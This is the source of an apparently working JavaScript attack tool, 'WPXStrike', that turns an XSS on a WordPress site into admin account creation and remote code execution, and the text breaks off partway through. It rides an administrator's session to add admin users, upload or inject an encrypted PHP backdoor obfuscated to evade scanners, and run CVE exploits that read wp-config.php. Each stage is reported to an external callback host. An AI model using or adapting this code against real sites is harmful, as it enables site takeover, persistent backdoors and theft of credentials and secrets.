/*
              ;,_            ,
                 _uP~"b          d"u,
                dP'   "b       ,d"  "o
               d"    , `b     d"'    "b
              l] [    " `l,  d"       lb
              Ol ?     "  "b`"=uoqo,_  "l
            ,dBb "b        "b,    `"~~TObup,_
          ,d" (db.`"         ""     "tbc,_ `~"Yuu,_
        .d" l`T'  '=                      ~     `""Yu,
      ,dO` gP,                           `u,   b,_  "b7
     d?' ,d" l,                           `"b,_ `~b  "1
   ,8i' dl   `l                 ,ggQOV",dbgq,._"  `l  lb      WPXStrike (https://github.com/nowak0x37/WPXStrike)
  .df' (O,    "             ,ggQY"~  , @@@@@d"bd~  `b "1         v2 - built with codex agent && deepseek ai
 .df'   `"           -=@QgpOY""     (b  @@@@P db    `Lp"b,
.d(                  _               "ko "=d_,Q`  ,_  "  "b,
Ql         .         `"qo,._          "tQo,_`""bo ;tb,    `"b,
qQ         |L           ~"QQQgggc,_.,dObc,opooO  `"~~";.   __,7,
qp         t\io,_           `~"TOOggQV""""        _,dg,_ =PIQHib.
`qp        `Q["tQQQo,_                          ,pl{QOP"'   7AFR`
  `         `tb  '""tQQQg,_             p" "b   `       .;-.`Vl'
             "Yb      `"tQOOo,__    _,edb    ` .__   /`/'|  |b;=;.__
                           `"tQQQOOOOP""`"\QV;qQObob"`-._`\_~~-._
                                """"    ._        /   | |oP"\_   ~\ ~\_~\
                                        `~"\ic,qggddOOP"|  |  ~\   `\~-._
                                          ,qP`"""|"   | `\ `;   `\   `\
                               _        _,p"     |    |   `\`;    |    |
                                 `"boo,._dP"       `\_  `\    `\|   `\   ;
                                 `"7tY~'            `\  `\    `|_   |
                                                      `~\  |
    @Author: Hudson Nowak
*/

/*
   WPXStrike - elevate an XSS to Privilege Escalation / RCE on WordPress.

   HOW TO USE
   1. Edit CONFIG below (target, module, credentials, backdoor names...).
   2. Serve this file (e.g. php -S 0.0.0.0:80 -t .).
   3. Trigger the XSS on the target with a logged-in admin session:
        https://target/?q=<script src="//VPS/WPXStrike.js"></script>
   4. The module runs asynchronously and reports each stage to CONFIG.Callback
      (optional) and to window.__WPX_RESULT__ (handy for automated testing).

   MODULES
     CreateAccount  - create a WordPress user (Privilege Escalation)
     UploadPlugin   - upload + activate a generated backdoor plugin (RCE)
     EditPlugin     - inject a backdoor into an editable plugin PHP file (RCE)
     EditTheme      - inject a backdoor into an editable theme PHP file (RCE)
    Custom_Exploits - run custom CVE exploits against third-party / legacy plugins
                      (RevSlider LFI, Duplicator file read, Simple Job Board LFI,
                      WP File Manager RCE)
     All            - run every module above in sequence (CreateAccount ->
                      UploadPlugin -> EditPlugin -> EditTheme -> Custom_Exploits).
                      EditPlugin/EditTheme each use their own default file, and
                      Cleanup reverts each module after it verifies.

   SAFETY
     Set CONFIG.Cleanup = true to revert the change after verifying it:
       CreateAccount -> deletes the created user
       UploadPlugin  -> deactivates + deletes the uploaded plugin
       EditPlugin/EditTheme -> restores the original file content
      Custom_Exploits -> deletes the payload uploaded by the WP File Manager exploit
*/

// ************************************ ~% Config %~ ************************************ //

var CONFIG = {
    // Target WordPress installation (trailing slash optional).
    Target: "https://localhost/",

    // Optional endpoint receiving a JSON report of every stage
    // (Burp Collaborator / Interactsh / your own listener). Empty = disabled.
    Callback: "https://o1qurwlapvbh75nka2kxdm881z7qvij7.oastify.com/",

    // Module to run: "CreateAccount" | "UploadPlugin" | "EditPlugin" | "EditTheme" | "Custom_Exploits" | "All"
    Module: "Custom_Exploits",

    // true = revert the change after it has been verified (lab-safe mode).
    Cleanup: false,

    // --- WPCreateAccount ---
    Username: "user",
    Password: "xK9#qL2!vM4@zR7",
    Email: "user@example.com",
    Role: "administrator",            // administrator | editor | author | contributor | subscriber
    FirstName: "", // (optional)
    LastName: "", // (optional)

    // --- WPUploadCustomPlugin ---
    PluginName: "WPXStrike",
    PluginFile: "index.php",          // main plugin file inside the generated zip
    PluginDescription: "WPXStrike is a powerful analytics plugin for WordPress that provides you with deep insights into your website's performance and user behavior.",
    PluginVersion: "5.2",

    // --- WPEditPlugins / WPEditThemes ---
    // Any PHP file exposed by the plugin/theme editor can be targeted. Leave File/Plugin/Theme empty to auto-pick a default based on the detected WordPress version.
    File: "",                         // e.g. "hello.php" or "patterns/hidden-404.php"
    Plugin: "",                       // EditPlugin only, e.g. "hello.php"
    Theme: "",                        // EditTheme only, e.g. "twentytwentyfive"

    // --- WPCustomExploits ---
    Exploit: "",                      // specific exploit id or CVE (e.g. "cve-2020-35749"); empty = auto (try all)
    ExploitFile: "wp-config.php",     // file to read for "file-read" exploits

    // --- Backdoor (shared by all modules) ---
    BackdoorParam: "l",        // POST param holding base64 callback name (e.g. "system")
    BackdoorCodeParam: "ll",   // POST param holding base64 code passed to the callback
    BackdoorCode: "",          // command executed to verify RCE - (optional)

    // Command cipher for the RCE channel: "plain" (base64 only), "xor" or "aes".
    // The PHP payload decrypts commands with BackdoorKey before execution.
    BackdoorCipher: "aes",
    BackdoorKey: "l4x#yL21!vN1#wT6",

    // Uploads are stored in a random folder when true (folder name = zip basename).
    Randomize: true,

    // --- Stealth ---
    Recon: false,             // true = also fetch the logged-in user (profile.php + REST users/me, noisier)
    Jitter: 300,              // max random delay (ms) added before each request to pace activity; 0 = off
    PayloadPrefix: "",        // WP File Manager payload filename prefix ('' = random letters)

    // Extra attempts for the initial page fetches.
    Retries: 2
};


// ************************************ ~% Engine %~ ************************************ //

var TARGET = CONFIG.Target;
if (TARGET.substr(-1) !== "/") TARGET += "/";

var uploadedPlugin = null;

var RESULT = (window.__WPX_RESULT__ = {
    module: CONFIG.Module,
    version: "?",
    started: new Date().toUTCString(),
    finished: null,
    result: "error",
    user: null,
    stages: []
});

function logStage(stage, ok, message, data) {
    RESULT.stages.push({ stage: stage, ok: !!ok, message: message, data: data || null });
    if (CONFIG.Callback) {
        try {
            var x = new XMLHttpRequest();
            x.open("POST", CONFIG.Callback, true);
            x.send(JSON.stringify({
                Host: TARGET,
                Module: CONFIG.Module,
                Stage: stage,
                Success: !!ok,
                Message: message,
                Data: data || null,
                User: RESULT.user || null,
                Date: new Date().toUTCString()
            }));
        } catch (e) { /* callback is best-effort */ }
    }
}

function request(method, url, body, headers, tries) {
    tries = tries || 0;
    return new Promise(function (resolve, reject) {
        var xhr = new XMLHttpRequest();
        xhr.open(method, url, true);
        if (headers) {
            Object.keys(headers).forEach(function (k) { xhr.setRequestHeader(k, headers[k]); });
        }
        xhr.onload = function () { resolve({ status: xhr.status, text: xhr.responseText }); };
        xhr.onerror = function () {
            if (tries < CONFIG.Retries) {
                setTimeout(function () {
                    request(method, url, body, headers, tries + 1).then(resolve, reject);
                }, 500 * (tries + 1));
            } else {
                reject(new Error("network error: " + url));
            }
        };
        var jitter = Math.floor((CONFIG.Jitter || 0) * Math.random());
        setTimeout(function () {
            try { xhr.send(body); } catch (e) { reject(e); }
        }, jitter);
    });
}

function httpGet(url) { return request("GET", url, null, null, 0); }

function httpPost(url, data) {
    return request("POST", url, data, { "Content-Type": "application/x-www-form-urlencoded" }, 0);
}

function httpUpload(url, formData) { return request("POST", url, formData, null, 0); }

function extract(regex, text) {
    if (!text) return null;
    var m = text.match(regex);
    return m ? m[1] : null;
}

function htmlDecode(s) {
    return s
        .replace(/&lt;/g, "<")
        .replace(/&gt;/g, ">")
        .replace(/&quot;/g, '"')
        .replace(/&#0?39;/g, "'")
        .replace(/&amp;/g, "&");
}

function getCurrentUser() {
    var info = { ID: null, Username: "", DisplayName: "", Email: "", Roles: [], Capabilities: null, Source: "disabled" };
    if (!CONFIG.Recon) return Promise.resolve(info);
    function restFromDashboard(html) {
        var wm = html.match(/wpApiSettings\s*=\s*(\{.*?\});/);
        if (!wm) return null;
        try {
            var w = JSON.parse(wm[1]);
            var root = w.root || TARGET + "index.php?rest_route=/";
            if (!w.nonce) return null;
            return request("GET", root + "wp/v2/users/me&context=edit", null, { "X-WP-Nonce": w.nonce }, 0).then(function (r2) {
                try {
                    var u = JSON.parse(r2.text);
                    info.ID = u.id;
                    info.Username = u.slug || info.Username;
                    info.DisplayName = u.name || info.DisplayName;
                    info.Email = u.email || info.Email;
                    info.Roles = u.roles || [];
                    info.Capabilities = u.capabilities || null;
                    info.Source = "rest";
                } catch (e) { /* keep the profile fields */ }
                return info;
            }).catch(function () { return info; });
        } catch (e) {
            return null;
        }
    }
    return httpGet(TARGET + "wp-admin/profile.php").then(function (r) {
        var html = r.text || "";
        info.Username = htmlDecode(extract(/id="user_login"[^>]*value="([^"]*)"/, html) || "");
        info.Email = htmlDecode(extract(/id="email"[^>]*value="([^"]*)"/, html) || "");
        info.Source = (info.Username || info.Email) ? "profile" : "none";
        return httpGet(TARGET + "wp-admin/").then(function (r2) {
            var rest = restFromDashboard(r2.text || "");
            return rest ? rest : info;
        }).catch(function () { return info; });
    }).catch(function () { return info; });
}
// ************************************ ~% Crypto helpers ~% ************************************ //

function utf8Bytes(s) { return new TextEncoder().encode(s); }

function xorBytes(bytes, key) {
    var out = new Uint8Array(bytes.length);
    for (var i = 0; i < bytes.length; i++) out[i] = bytes[i] ^ key.charCodeAt(i % key.length);
    return out;
}

function b64FromBytes(bytes) {
    var bin = "";
    for (var i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
    return btoa(bin);
}

function b64(s) { return btoa(unescape(encodeURIComponent(s))); }

function randomString(n) {
    var chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    var out = "";
    for (var i = 0; i < n; i++) out += chars.charAt(Math.floor(Math.random() * chars.length));
    return out;
}

// Encrypt a command for the backdoor; resolves to the base64 POST value.
// "plain" -> base64(command); "xor" -> base64(command XOR key);
// "aes"   -> base64(IV + AES-128-CBC(command)) using WebCrypto (secure context only).
function encryptCommand(cmd) {
    var cipher = CONFIG.BackdoorCipher || "plain";
    var key = CONFIG.BackdoorKey || "";
    if (cipher === "xor" && key) {
        return Promise.resolve(b64FromBytes(xorBytes(utf8Bytes(cmd), key)));
    }
    if (cipher === "aes" && key && window.crypto && window.crypto.subtle) {
        return window.crypto.subtle.digest("SHA-256", utf8Bytes(key)).then(function (digest) {
            var kd = new Uint8Array(digest).slice(0, 16);
            return window.crypto.subtle.importKey("raw", kd, { name: "AES-CBC" }, false, ["encrypt"])
                .then(function (k) {
                    var iv = window.crypto.getRandomValues(new Uint8Array(16));
                    return window.crypto.subtle.encrypt({ name: "AES-CBC", iv: iv }, k, utf8Bytes(cmd))
                        .then(function (ct) {
                            var out = new Uint8Array(16 + ct.byteLength);
                            out.set(iv, 0);
                            out.set(new Uint8Array(ct), 16);
                            return b64FromBytes(out);
                        });
                });
        });
    }
    return Promise.resolve(b64(cmd));
}

function detectVersion() {
    return httpGet(TARGET + "wp-admin/").then(function (r) {
        return extract(/WordPress\s+([\d.]+)/, r.text) || "unknown";
    }).catch(function () { return "unknown"; });
}

// ************************************ ~% Backdoor ~% ************************************ //

function phpEscape(s) {
    return s.replace(/\\/g, "\\\\").replace(/'/g, "\\'");
}

function phpHex(s) {
    // Emit s as a PHP double-quoted string with every byte hex-escaped, so
    // function names like "base64_decode" never appear as plaintext.
    var out = "";
    for (var i = 0; i < s.length; i++) {
        var h = s.charCodeAt(i).toString(16);
        out += "\\x" + (h.length < 2 ? "0" + h : h);
    }
    return '"' + out + '"';
}

function payloadPHP() {
    // Injected PHP statements (placed right after the first "<?php" tag).
    // Keyword function names are emitted hex-escaped (phpHex) and the
    // variables use short, innocuous names to dodge signature scanners.
    var cipher = CONFIG.BackdoorCipher || "plain";
    var key = CONFIG.BackdoorKey || "";
    var cbParam = CONFIG.BackdoorParam;
    var codeParam = CONFIG.BackdoorCodeParam;
    var vCB = "nd";     // decoded callback name
    var vCode = "xb";   // encoded command
    var b64 = phpHex("base64_decode");
    var lines = [
        "",
        "$" + vCB + "=" + b64 + "($_POST['" + cbParam + "']);",
        "$" + vCode + "=" + b64 + "($_POST['" + codeParam + "']);",
        "if ($" + vCB + "!=='' && $" + vCode + "!=='') {"
    ];
    if (cipher === "xor" && key) {
        lines.push(
            "    $kk='" + phpEscape(key) + "';",
            "    $dr='';",
            "    for($ix=0;$ix<" + phpHex("strlen") + "($" + vCode + ");$ix++)$dr.=$" + vCode + "[$ix]^$kk[$ix%" + phpHex("strlen") + "($kk)];",
            "    $" + vCB + "($dr);"
        );
    } else if (cipher === "aes" && key) {
        lines.push(
            "    $kk=" + phpHex("substr") + "(" + phpHex("hash") + "('sha256','" + phpEscape(key) + "',true),0,16);",
            "    $ivv=" + phpHex("substr") + "($" + vCode + ",0,16);",
            "    $ctt=" + phpHex("substr") + "($" + vCode + ",16);",
            "    $dr=" + phpHex("openssl_decrypt") + "($ctt,'aes-128-cbc',$kk,1,$ivv);",
            "    if($dr!==false){$" + vCB + "($dr);}"
        );
    } else {
        lines.push("    $" + vCB + "($" + vCode + ");");
    }
    lines.push("}", "");
    return lines.join("\n");
}

function pluginPhp() {
    // Standalone backdoor plugin main file (plugin header included).
    return "<?php\n" +
        "/*\n * " + CONFIG.PluginName + "\n * @wordpress-plugin\n" +
        " * Plugin Name: " + CONFIG.PluginName + "\n" +
        " * Description: " + CONFIG.PluginDescription + "\n" +
        " * Version: " + CONFIG.PluginVersion + "\n */\n" +
        payloadPHP().replace(/^\n/, "");
}

function injectPayload(original) {
    var i = original.indexOf("<?php");
    if (i === -1) return original;
    return original.slice(0, i + 5) + payloadPHP() + original.slice(i + 5);
}

function verifyBackdoor(url) {
    var token = "t" + randomString(8);
    var send = function (cmd) {
        return encryptCommand(cmd).then(function (enc) {
            if (!enc) return null;
            return httpPost(url,
                CONFIG.BackdoorParam + "=" + encodeURIComponent(b64("system")) +
                "&" + CONFIG.BackdoorCodeParam + "=" + encodeURIComponent(enc)
            );
        });
    };
    return send("echo " + token).then(function (r) {
        if (r === null) {
            logStage("backdoor", false, "Backdoor verify skipped: cipher unavailable in this context");
            return false;
        }
        var ok = r.text.indexOf(token) !== -1;
        logStage("backdoor", ok, ok ? "Backdoor reachable (token echo)" : "Backdoor not reachable", ok ? null : r.text.slice(0, 200));
        if (!ok || !CONFIG.BackdoorCode) return ok;
        return send(CONFIG.BackdoorCode).then(function (r2) {
            if (r2 === null) {
                logStage("backdoor-rce", false, "RCE verify skipped: cipher unavailable in this context");
                return true;
            }
            var snippet = r2.text.replace(/<[^>]+>/g, " ").replace(/\s+/g, " ").slice(0, 300);
            var ok2 = snippet.trim().length > 0;
            logStage("backdoor-rce", ok2, ok2 ? "Command executed (decrypted server-side)" : "Command produced no output", ok2 ? snippet : null);
            return ok2;
        }).catch(function () { return false; });
    }).catch(function (e) {
        logStage("backdoor", false, "Backdoor request failed: " + e.message);
        return false;
    });
}

// ************************************ ~% ZIP builder ~% ************************************ //

var CRC_TABLE = (function () {
    var t = [];
    for (var n = 0; n < 256; n++) {
        var c = n;
        for (var k = 0; k < 8; k++) c = (c & 1) ? (0xEDB88320 ^ (c >>> 1)) : (c >>> 1);
        t[n] = c >>> 0;
    }
    return t;
})();

function crc32(bytes) {
    var c = 0xFFFFFFFF;
    for (var i = 0; i < bytes.length; i++) c = CRC_TABLE[(c ^ bytes[i]) & 0xFF] ^ (c >>> 8);
    return (c ^ 0xFFFFFFFF) >>> 0;
}

// Build a ZIP archive in memory (store method, no compression).
// files: [{ name: "folder/index.php", data: Uint8Array }]
function buildZip(files) {
    var enc = new TextEncoder();
    var parts = [];
    var central = [];
    var offset = 0;
    var dosTime = 0;
    var dosDate = 0x21; // 1980-01-01
    files.forEach(function (f) {
        var name = enc.encode(f.name);
        var crc = crc32(f.data);

        var lh = new Uint8Array(30);
        var dv = new DataView(lh.buffer);
        dv.setUint32(0, 0x04034b50, true);
        dv.setUint16(4, 20, true);
        dv.setUint16(6, 0, true);
        dv.setUint16(8, 0, true);          // method: store
        dv.setUint16(10, dosTime, true);
        dv.setUint16(12, dosDate, true);
        dv.setUint32(14, crc, true);
        dv.setUint32(18, f.data.length, true);
        dv.setUint32(22, f.data.length, true);
        dv.setUint16(26, name.length, true);
        dv.setUint16(28, 0, true);
        parts.push(lh, name, f.data);

        var cd = new Uint8Array(46);
        var cdv = new DataView(cd.buffer);
        cdv.setUint32(0, 0x02014b50, true);
        cdv.setUint16(4, 20, true);
        cdv.setUint16(6, 20, true);
        cdv.setUint16(8, 0, true);
        cdv.setUint16(10, 0, true);
        cdv.setUint16(12, dosTime, true);
        cdv.setUint16(14, dosDate, true);
        cdv.setUint32(16, crc, true);
        cdv.setUint32(20, f.data.length, true);
        cdv.setUint32(24, f.data.length, true);
        cdv.setUint16(28, name.length, true);
        cdv.setUint16(30, 0, true);
        cdv.setUint16(32, 0, true);
        cdv.setUint16(34, 0, true);
        cdv.setUint16(36, 0, true);
        cdv.setUint32(38, 0, true);
        cdv.setUint32(42, offset, true);
        central.push(cd, name);

        offset += 30 + name.length + f.data.length;
    });
    var centralSize = 0;
    central.forEach(function (p) { centralSize += p.length; });
    var eocd = new Uint8Array(22);
    var ev = new DataView(eocd.buffer);
    ev.setUint32(0, 0x06054b50, true);
    ev.setUint16(4, 0, true);
    ev.setUint16(6, 0, true);
    ev.setUint16(8, files.length, true);
    ev.setUint16(10, files.length, true);
    ev.setUint32(12, centralSize, true);
    ev.setUint32(16, offset, true);
    ev.setUint16(20, 0, true);
    parts = parts.concat(central);
    parts.push(eocd);
    var total = 0;
    parts.forEach(function (p) { total += p.length; });
    var out = new Uint8Array(total);
    var pos = 0;
    parts.forEach(function (p) { out.set(p, pos); pos += p.length; });
    return out;
}

// ************************************ ~% Module: CreateAccount ~% ************************************ //

function runCreateAccount() {
    return httpGet(TARGET + "wp-admin/user-new.php").then(function (r) {
        var nonce = extract(/name="_wpnonce_create-user"[^>]*value="([^"]+)"/, r.text);
        if (!nonce) {
            logStage("create-account", false, "Could not extract user-new nonce");
            return false;
        }
        var body =
            "action=createuser" +
            "&_wpnonce_create-user=" + encodeURIComponent(nonce) +
            "&_wp_http_referer=%2Fwp-admin%2Fuser-new.php" +
            "&user_login=" + encodeURIComponent(CONFIG.Username) +
            "&email=" + encodeURIComponent(CONFIG.Email) +
            "&first_name=" + encodeURIComponent(CONFIG.FirstName) +
            "&last_name=" + encodeURIComponent(CONFIG.LastName) +
            "&url=" +
            "&pass1=" + encodeURIComponent(CONFIG.Password) +
            "&pass2=" + encodeURIComponent(CONFIG.Password) +
            "&pw_weak=on" +
            "&role=" + encodeURIComponent(CONFIG.Role) +
            "&send_user_notification=1" +
            "&createuser=Add+New+User";
        return httpPost(TARGET + "wp-admin/user-new.php", body).then(function (r2) {
            var ok = /New user created/i.test(r2.text) ||
                (r2.text.indexOf(CONFIG.Username) !== -1 && /id=['"]user-\d+['"]/.test(r2.text));
            logStage("create-account", ok, ok ? "User created: " + CONFIG.Username : "User creation failed", {
                Username: CONFIG.Username, Email: CONFIG.Email, Role: CONFIG.Role
            });
            return ok;
        });
    }).catch(function (e) {
        logStage("create-account", false, "CreateAccount error: " + e.message);
        return false;
    });
}

function cleanupCreateAccount() {
    return httpGet(TARGET + "wp-admin/users.php").then(function (r) {
        var rows = r.text.split("<tr");
        var row = null;
        for (var i = 0; i < rows.length; i++) {
            if (rows[i].indexOf(CONFIG.Username) !== -1) { row = rows[i]; break; }
        }
        if (!row) {
            logStage("cleanup-user", false, "Created user not found in users list");
            return false;
        }
        var m = row.match(/href=['"]([^'"]*action=delete[^'"]*)['"]/);
        if (!m) {
            logStage("cleanup-user", false, "Could not extract delete link for user");
            return false;
        }
        var id = extract(/user=(\d+)/, m[1]) || extract(/user%3D(\d+)/, m[1]);
        var delUrl = m[1].replace(/&amp;/g, "&").replace(/&#0?38;/g, "&");
        if (!/^https?:/.test(delUrl)) delUrl = TARGET + "wp-admin/" + delUrl;
        return httpGet(delUrl).then(function (r2) {
            var nonce = extract(/name="_wpnonce"[^>]*value="([^"]+)"/, r2.text);
            var users = [];
            var opts = [];
            (r2.text.match(/name="users\[\]"[^>]*value="([^"]+)"/g) || []).forEach(function (s) {
                var v = extract(/value="([^"]+)"/, s);
                if (v) users.push(v);
            });
            (r2.text.match(/name="delete_option\[\d+\]"[^>]*value="([^"]+)"/g) || []).forEach(function (s) {
                var v = extract(/value="([^"]+)"/, s);
                if (v) opts.push(v);
            });
            var body = "action=dodelete&_wpnonce=" + encodeURIComponent(nonce || "") + "&submit=Confirm+Deletion";
            users.forEach(function (u) { body += "&users[]=" + encodeURIComponent(u); });
            opts.forEach(function (v, i) { body += "&delete_option[" + (users[i] || id) + "]=" + encodeURIComponent(v); });
            return httpPost(TARGET + "wp-admin/users.php", body).then(function (r3) {
                var gone = htmlDecode(r3.text).indexOf(CONFIG.Username) === -1;
                logStage("cleanup-user", gone, gone ? "User removed: " + CONFIG.Username : "User still present");
                return gone;
            });
        });
    }).catch(function (e) {
        logStage("cleanup-user", false, "Cleanup error: " + e.message);
        return false;
    });
}

// ************************************ ~% Module: UploadPlugin ~% ************************************ //

function runUploadPlugin() {
    return httpGet(TARGET + "wp-admin/plugin-install.php?tab=upload").then(function (r) {
        var nonce = extract(/name="_wpnonce"[^>]*value="([^"]+)"/, r.text);
        if (!nonce) {
            logStage("upload-plugin", false, "Could not extract upload nonce");
            return false;
        }
        var pluginFile = CONFIG.PluginFile || "index.php";
        var folder = CONFIG.Randomize ? CONFIG.PluginName + "_" + randomString(8) : CONFIG.PluginName;
        var zipName = folder + ".zip";
        var zip = buildZip([{ name: folder + "/" + pluginFile, data: utf8Bytes(pluginPhp()) }]);
        var fd = new FormData();
        fd.append("_wpnonce", nonce);
        fd.append("_wp_http_referer", "/wp-admin/plugin-install.php?tab=upload");
        fd.append("pluginzip", new Blob([zip], { type: "application/zip" }), zipName);
        fd.append("install-plugin-submit", "Install Now");
        return httpUpload(TARGET + "wp-admin/update.php?action=upload-plugin", fd).then(function (r2) {
            var ok = r2.text.indexOf("Plugin installed successfully") !== -1;
            logStage("upload-plugin", ok, ok ? "Plugin uploaded" : "Plugin upload failed", ok ? null : r2.text.slice(0, 300));
            if (!ok) return false;
            uploadedPlugin = { folder: folder, file: pluginFile, slug: folder + "/" + pluginFile };
            var act = extract(/href=['"]([^'"]*action=activate[^'"]*)['"]/, r2.text);
            if (!act) {
                logStage("activate-plugin", false, "Could not extract activation link");
                return false;
            }
            var actUrl = act.replace(/&amp;/g, "&").replace(/&#0?38;/g, "&");
            if (!/^https?:/.test(actUrl)) actUrl = TARGET + "wp-admin/" + actUrl;
            return httpGet(actUrl).then(function (r3) {
                var active = /Plugin activated/i.test(r3.text);
                logStage("activate-plugin", active, active ? "Plugin activated: " + uploadedPlugin.slug : "Plugin activation failed");
                if (!active) return false;
                return verifyBackdoor(TARGET + "wp-content/plugins/" + folder + "/" + pluginFile);
            });
        });
    }).catch(function (e) {
        logStage("upload-plugin", false, "UploadPlugin error: " + e.message);
        return false;
    });
}

function cleanupUploadPlugin(plugin) {
    var folder = plugin.folder;
    return httpGet(TARGET + "wp-admin/plugins.php").then(function (r) {
        var row = findPluginRow(r.text, folder);
        if (!row) {
            logStage("cleanup-plugin", false, "Plugin row not found on plugins page");
            return false;
        }
        var deact = extractLink(row, "action=deactivate");
        if (!deact) {
            logStage("cleanup-plugin", false, "Could not extract deactivate link");
            return false;
        }
        return httpGet(absAdmin(deact)).then(function () {
            return httpGet(TARGET + "wp-admin/plugins.php").then(function (r2) {
                var row2 = findPluginRow(r2.text, folder);
                if (!row2) {
                    logStage("cleanup-plugin", true, "Plugin already removed");
                    return true;
                }
                var del = extractLink(row2, "action=delete-selected");
                if (!del) {
                    logStage("cleanup-plugin", false, "Could not extract delete link");
                    return false;
                }
                return httpGet(absAdmin(del)).then(function (r3) {
                    var nonce = extract(/name="_wpnonce"[^>]*value="([^"]+)"/, r3.text);
                    var checked = [];
                    (r3.text.match(/name="checked\[\]"[^>]*value="([^"]+)"/g) || []).forEach(function (s) {
                        var v = extract(/value="([^"]+)"/, s);
                        if (v) checked.push(v);
                    });
                    var body = "verify-delete=1&action=delete-selected&_wpnonce=" + encodeURIComponent(nonce || "") +
                        "&submit=Yes%2C+delete+these+files";
                    checked.forEach(function (c) { body += "&checked[]=" + encodeURIComponent(c); });
                    return httpPost(TARGET + "wp-admin/plugins.php", body).then(function (r4) {
                        var gone = r4.text.indexOf(folder) === -1;
                        logStage("cleanup-plugin", gone, gone ? "Plugin removed: " + plugin.slug : "Plugin still present");
                        return gone;
                    });
                });
            });
        });
    }).catch(function (e) {
        logStage("cleanup-plugin", false, "Cleanup error: " + e.message);
        return false;
    });
}

// ************************************ ~% Module: EditPlugin / EditTheme ~% ************************************ //

function defaultEditFile(type) {
    var major = parseInt(RESULT.version, 10) || 0;
    return type === "plugin" ? "hello.php"
        : (major >= 5 ? "patterns/hidden-404.php" : "hello.php");
}

function runEditModule(type) {
    var file = CONFIG.File || defaultEditFile(type);
    var slug = (type === "plugin") ? CONFIG.Plugin : CONFIG.Theme;
    if (!file || !slug) {
        logStage("edit-" + type, false, "CONFIG.File and CONFIG." + (type === "plugin" ? "Plugin" : "Theme") + " are required");
        return false;
    }
    var editor = type === "plugin"
        ? TARGET + "wp-admin/plugin-editor.php?file=" + encodeURIComponent(file) + "&plugin=" + encodeURIComponent(slug)
        : TARGET + "wp-admin/theme-editor.php?file=" + encodeURIComponent(file) + "&theme=" + encodeURIComponent(slug);
    var original = null;
    return httpGet(editor).then(function (r) {
        var nonce = extract(/name="nonce"[^>]*value="([^"]+)"/, r.text);
        original = extract(/<textarea[^>]*id="newcontent"[^>]*>([\s\S]*?)<\/textarea>/, r.text);
        if (original !== null) original = htmlDecode(original);
        if (!nonce || original === null) {
            logStage("edit-" + type, false, "Unable to extract nonce or file content from editor page", { nonce: !!nonce, content: original !== null });
            return false;
        }
        logStage("edit-" + type + "-read", true, "Editor page loaded, captured original file (" + original.length + " bytes)");
        var newContent = injectPayload(original);
        return saveFile(editor, nonce, newContent, file, slug, type).then(function (ok) {
            if (!ok) return false;
            var url = type === "plugin"
                ? TARGET + "wp-content/plugins/" + file
                : TARGET + "wp-content/themes/" + slug + "/" + file;
            return verifyBackdoor(url).then(function (bd) {
                if (!bd) return false;
                if (CONFIG.Cleanup) return restoreFile(editor, nonce, original, file, slug, type);
                return true;
            });
        });
    }).catch(function (e) {
        logStage("edit-" + type, false, e.message);
        return false;
    });
}

function saveFile(editor, nonce, content, file, slug, type) {
    var params =
        "action=update" +
        "&file=" + encodeURIComponent(file) +
        "&nonce=" + encodeURIComponent(nonce) +
        "&newcontent=" + encodeURIComponent(content) +
        (type === "plugin" ? "&plugin=" + encodeURIComponent(slug) : "&theme=" + encodeURIComponent(slug));
    return httpPost(editor, params).then(function (r) {
        var ok = /File edited successfully/i.test(r.text);
        logStage("edit-" + type + "-save", ok, ok ? "File edited successfully" : "Edit failed: " + r.text.slice(0, 200));
        return ok;
    });
}

function restoreFile(editor, nonce, original, file, slug, type) {
    return saveFile(editor, nonce, original, file, slug, type).then(function (ok) {
        logStage("cleanup-edit-" + type, ok, ok ? "File restored: " + file : "File restore failed");
        return ok;
    });
}

// ************************************ ~% Module: Custom_Exploits ~% ************************************ //

// ---------------------------------------------------------------------------
//  HOW TO ADD YOUR OWN CUSTOM EXPLOIT
// ---------------------------------------------------------------------------
//  1) Copy one of the templates below ("file-read", "rce" or "custom").
//  2) Fill the fields and call registerExploit({ ... }) right after this block.
//  3) Set CONFIG.Module = "Custom_Exploits" and CONFIG.Exploit = "<id>".
//
//  Common fields:
//    id    - unique lowercase id (use as the CONFIG.Exploit value)
//    cve   - CVE reference (display only)
//    name  - human readable description
//    type  - "file-read" | "rce" | "custom"
//
//  --- TEMPLATE: file-read (arbitrary file disclosure) ---------------------
//  registerExploit({
//      id: "my-plugin-lfi",
//      cve: "CVE-YYYY-NNNNN",
//      name: "My Plugin < 1.2 authenticated LFI",
//      type: "file-read",
//      // url = string template OR function(target, file, postId, traversal).
//      // Placeholders: {target} {file} {postId}; {traversal} is a "../" prefix.
//      // The runner tries each traversal until verify() passes, then logs the
//      // file size + a preview (self-verifying).
//      url: "{target}wp-admin/admin-ajax.php?action=my_plugin_read&file={traversal}{file}",
//      traversals: ["../", "../../../", "../../../../"],   // optional
//      verify: function (text) {                           // optional
//          return text.indexOf("SECRET_MARKER") !== -1;    // default: config/PHP markers
//      },
//      needsPost: false,          // true when a plugin post id is required
//      postType: ""               // e.g. "jobpost_applicants" when needsPost is true
//  });
//
//  --- TEMPLATE: rce (drop a PHP backdoor via a file-write endpoint) --------
//  registerExploit({
//      id: "my-plugin-rce",
//      cve: "CVE-YYYY-NNNNN",
//      name: "My Plugin < 1.2 unauthenticated RCE",
//      type: "rce",
//      // The built-in rce runner implements an elFinder-style file drop:
//      // upload (or mkfile+put) into filesDir through the connector, then
//      // verifyBackdoor(). The payload is a PHP backdoor using the same
//      // encrypted channel (BackdoorParam / BackdoorCodeParam / BackdoorCipher
//      // / BackdoorKey). With Cleanup: true the file is removed afterwards.
//      connector: "wp-content/plugins/my-plugin/lib/php/connector.php",
//      filesDir: "wp-content/plugins/my-plugin/lib/files/"
//  });
//
//  --- TEMPLATE: custom (full control - SSRF, SQLi, multi-step, anything) ---
//  registerExploit({
//      id: "my-plugin-sqli",
//      cve: "CVE-YYYY-NNNNN",
//      name: "My Plugin < 1.2 authenticated SQL injection",
//      type: "custom",
//      // run(ctx) returns a Promise that resolves to true/false.
//      run: function (ctx) {
//          // ctx = { id, cve, name, target, file, log, get, post, upload,
//          //         b64, randomString, payloadPHP, verifyBackdoor, CONFIG }
//          var nonce = "";
//          return ctx.get(ctx.target + "wp-admin/admin.php?page=my_plugin").then(function (r) {
//              var m = r.text.match(/name="_wpnonce"[^>]*value="([^"]+)"/);
//              nonce = m ? m[1] : "";
